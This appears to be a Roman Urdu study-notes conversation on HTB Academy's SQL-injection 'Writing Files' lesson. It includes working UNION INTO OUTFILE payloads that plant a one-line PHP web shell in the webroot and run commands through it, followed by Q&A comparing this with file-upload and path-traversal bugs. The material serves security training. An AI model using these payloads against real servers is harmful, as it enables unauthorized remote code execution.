Yeh HTB Academy ke **SQL Injection Fundamentals** ka **Section 15: Writing Files** hai. Pichlay section mein tumne LOAD_FILE() se server ki files *parhna* seekha tha; ab is section mein SQL Injection ke zariye server par apni **file likhna (write karna)** aur phir us se **Web Shell (Remote Code Execution - RCE)** banana sikhaya gaya hai.
Iska A to Z breakdown neeche hai:
### 1. Server Par File Likhne Ki 3 Shartein (Write File Privileges)
Aaj kal ke modern databases mein file write karna by-default band hota hai kyunke attacker web shell daal kar poora server control kar sakta hai. MySQL mein file likhne ke liye yeh **3 cheezein** honi zaroori hain:
 1. **DB User ke paas FILE privilege ho** (jo humne pichlay section mein check karna seekha tha).
 2. **MySQL ka global variable secure_file_priv restriction na laga raha ho**.
 3. **Operating System level par write access ho** — yani mysql user ko us folder (jaise /var/www/html/) mein file likhne ki Linux/Windows permission ho.
### 2. secure_file_priv Variable Kya Hai Aur Kaise Check Karein?
Yeh variable MySQL ko batata hai ke woh kis folder se files read/write kar sakta hai:
 * **Khali (Empty "") value:** Best case! Hum poore file system mein kahin bhi read/write kar saktay hain (jahan OS permission ho). (MariaDB mein aksar yeh empty hota hai).
 * **Koi specific path (e.g. /var/lib/mysql-files):** Sirf usi folder mein read/write ho sakti hai (MySQL ka default aksar yahi hota hai, jis se webroot mein shell likhna mushkil hota hai).
 * **NULL:** Kahin bhi file read/write nahi ho sakti.
**SQLi ke zariye iski value kaise dekhein?**
Normal MySQL mein SHOW VARIABLES LIKE 'secure_file_priv'; chalta hai, lekin UNION injection mein humein SELECT query chahiye hoti hai. Is liye hum information_schema.global_variables table use karte hain:
```sql
cn' UNION SELECT 1, variable_name, variable_value, 4 FROM information_schema.global_variables where variable_name="secure_file_priv"-- -

```
 * Screenshot mein dekho: SECURE_FILE_PRIV ke samne **empty (khali)** box aaya hai — iska matlab hai hum kahin bhi likh saktay hain!
### 3. SELECT ... INTO OUTFILE Ka Concept
Jaise SELECT data screen par dikhata hai, waise hi INTO OUTFILE 'path' us output ko seedha server ki file mein save kar deta hai:
 * **Table export karna:**
   ```sql
   SELECT * from users INTO OUTFILE '/tmp/credentials';
   
   ```
   Is se users table ka sara data /tmp/credentials file mein chala jayega.
 * **Apni marzi ka text/code likhna:**
   ```sql
   SELECT 'this is a test' INTO OUTFILE '/tmp/test.txt';
   
   ```
   Yeh /tmp/test.txt banayega aur us mein this is a test likh dega (file ka owner mysql user hoga).
 * *(Tip: Agar kisi bari ya binary file ko likhna ho to FROM_BASE64("...") use karte hain taake quotes ya special characters query ko break na karein.)*
### 4. SQL Injection Se Webroot Mein File Likhna
Ab humein file aisi jagah likhni hai jahan se browser usay khol sakay — yani **Web Root** (Linux Apache par aam taur par /var/www/html/).
 * **Webroot kaise dhundhein?**
   1. LOAD_FILE() se server config parho (Apache: /etc/apache2/apache2.conf, Nginx: /etc/nginx/nginx.conf, Windows IIS: %WinDir%\System32\Inetsrv\Config\ApplicationHost.config).
   2. Ya ffuf se common webroot paths fuzz karo.
   3. Ya error messages se path dekho.
 * **Test File Likhne Ka Payload:**
   ```sql
   cn' union select 1,'file written successfully!',3,4 into outfile '/var/www/html/proof.txt'-- -
   
   ```
   Jab page par koi error na aaye, to browser mein http://<IP>:<PORT>/proof.txt kholo.
   Wahan likha aayega: 1 file written successfully! 3 4.
   *(Note: 1, 3, 4 is liye aaye kyunke poori UNION row file mein likhi gayi; file ko saaf rakhne ke liye numbers ki jagah khali quotes "" use karte hain.)*
### 5. Web Shell Likhna (SQLi Se Seedha RCE!)
Jab confirm ho gaya ke /var/www/html/ mein file likhi ja rahi hai, to ab plain text ki jagah aik chhota sa **PHP Web Shell** likho:
```php
<?php system($_REQUEST[0]); ?>

```
Yeh PHP code URL ya POST mein diye gaye 0 parameter ko Linux command bana kar server par run karta hai.
**Final UNION Payload:**
```sql
cn' union select "",'<?php system($_REQUEST[0]); ?>', "", "" into outfile '/var/www/html/shell.php'-- -

```
 * **Verify aur Command Run Karna:**
   Browser mein jao:
   ```text
   http://<IP>:<PORT>/shell.php?0=id
   
   ```
   Output aayega:
   ```text
   uid=33(www-data) gid=33(www-data) groups=33(www-data)
   
   ```
   Iska matlab hai tumhe **Remote Code Execution (RCE)** mil gayi hai aur ab tum server par koi bhi Linux command (ls, cat, reverse shell waghera) chala saktay ho!

---

### Q

Yani iss pooray section main yeh btaya gya hai ky kis tarah hum kis web application pr sqli ki wajah sy hum web server tk ghuss skty hain or kis tarah iusko apny control main ly skty hain, yeh itna easy kaam nhi hai isky liye jo website main normal user hai iusky pass bhot saari permissions honi chahie jaisy read and write waghaira ki taab hi yeh possible hoo skta hai warna nhi hoo skta, or isky liye hum shell.php ki file ko web server main upload krty hain jis main hamara malicious payload likha jota hai or php file hony ki wajah sy jo web server hai Linux woh isay execute kr deta hai or yoon web server hamary control main aa jata hai or hum kali linux wali commands ius main chala kr baki websites ka control bhi hasil kr skty hain or bhot kuch lekin iss ky liye yeh bi hai ky apko linux ki bhi commands aani chahie or yeh jo permission waghaira hoti hai inko read and write krna aana chahie

### A

Bilkul — tumne core idea bilkul sahi pakar liya hai, bas do chhoti si technical distinctions ko clean kar lo taake concept 100% accurate rahe:
### 1. Tumhari Samajh Mein Jo Bilkul Sahi Hai
 * **SQLi se Server Access:** Haan, agar DB aur web server ki conditions mil jayein to SQLi sirf data leak tak nahi rehti, balkay web shell ke zariye server par code execution tak ja sakti hai.
 * **Aasan Kaam Nahi:** Real world mein yeh kaam bohot kam jagah hota hai kyunke strict permissions, secure_file_priv, WAFs, aur prepared statements aksar rasta band kar dete hain.
 * **Linux Commands Ki Zaroorat:** Web shell milne ke baad aage badhne, files dekhne, aur privileges samajhne ke liye Linux commands aana bohot zaroori hai.
### 2. Do Chhoti Si Technical Corrections
 1. **Website Ka Normal User Nahi, DB User + OS Permissions:** Yahan main check **database user** ke FILE privilege, secure_file_priv variable, aur OS level par mysql user ki write permission ka hota hai — sirf kisi normal website account ka nahi.
 2. **Baki Websites Ka Control Automatically Nahi Milta:** shell.php run hone par tumhe us web server user (jaise www-data) ki access milti hai. Usi server par koi aur site ho to **OS/folder permissions** aur **privilege escalation** ke bina har site ka control automatically nahi mil jata.

### 3. Chhota Sa Extra Point
 * shell.php ko upload karne ke bajaye hum INTO OUTFILE se **directly webroot mein write** karte hain, aur agar PHP code ke andar <?php ya quotes filter hon to base64/encoding tricks kaam aati hain.
Yeh concept ab tumhare GitHub notes mein aik clean "SQLi to RCE" entry ke taur par ja sakta hai.

---

### Q

Or yeh kaam yani shell.php hum web security ki aik or vulnerability hai mujy naam sahi sy nhi pata lekin shahid path traversal hai ya phir file upload vulnerability hai jis main hum same yehi kaam krni ki koshish krty hain ky hamari php file web server pr upload hoo jaye takay access mil saky

### A

Bilkul sahi yaad aaya — tumhara shak **File Upload Vulnerability** (aur kabhi-kabhi **Path Traversal** ke saath mil kar) ki taraf hi ja raha hai.
### 1. Kaunsi Vulnerability Se shell.php Ka End Goal Milta Hai?
 * **Unrestricted File Upload (File Upload Vulnerability):** Yeh sab se direct match hai. Yahan application mein profile pic, document, ya avatar upload karne ka feature hota hai, aur agar extension/MIME/content check weak ho to hum shell.php upload kar ke execute karwa saktay hain.
 * **Path Traversal (Directory Traversal):** Yeh *khud* aam taur par shell.php execute nahi karwati; yeh aksar files **read** karne ke liye hoti hai (jaise ../../etc/passwd). Lekin agar **File Upload + Path Traversal** mil jayein (e.g. filename mein ../shell.php de kar webroot ya executable folder mein move karwa diya), to RCE ban sakti hai.
 * **Local File Inclusion (LFI):** Yeh bhi aksar shell.php ke saath aati hai — agar tum kisi non-PHP file (jaise avatar.jpg ya log file) mein PHP code daal sako aur LFI use execute kar de.
### 2. Teeno Ka Chhota Sa Farq
| Vulnerability | Main Kaam | shell.php Se Relation |
|---|---|---|
| **SQLi (Writing Files)** | DB query se disk par file likhna | Direct INTO OUTFILE se shell.php likh kar RCE |
| **File Upload** | Upload form se file bhejna | Weak validation bypass kar ke shell.php upload |
| **Path Traversal** | Relative path (../) se folder se bahar jana | Akela RCE nahi; upload ke saath mil kar location badal sakta hai |

### 3. Tumhare Roadmap Ke Liye Tip
Jab tum HTB/PortSwigger par **SQLi** ke baad aage badho ge, to **File Upload** aur **File Inclusion (LFI/RFI)** dono ko zaroor dekhna — kyunke end-game (web shell / RCE) ka mindset teeno mein almost wahi hota hai.


